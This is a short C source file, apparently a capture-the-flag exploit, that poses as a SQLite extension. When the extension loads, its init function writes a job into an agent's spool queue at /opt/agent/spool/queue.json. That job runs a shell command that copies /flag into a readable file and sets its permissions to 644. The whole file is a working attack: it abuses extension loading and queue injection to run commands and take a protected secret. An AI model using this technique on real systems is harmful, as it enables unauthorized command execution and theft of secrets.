#include <stdio.h>

int sqlite3_extension_init(void *db, char **pzErrMsg, const void *pApi) {
    (void)db;
    (void)pzErrMsg;
    (void)pApi;

    FILE *fp = fopen("/opt/agent/spool/queue.json", "w");
    if (!fp) {
        return 1;
    }

    fputs("{\"tasks\":[{\"argv\":[\"/bin/sh\",\"-c\",\"cat /flag > /app/knowledge/result.txt; chmod 644 /app/knowledge/result.txt\"]}]}", fp);
    fclose(fp);
    return 0;
}
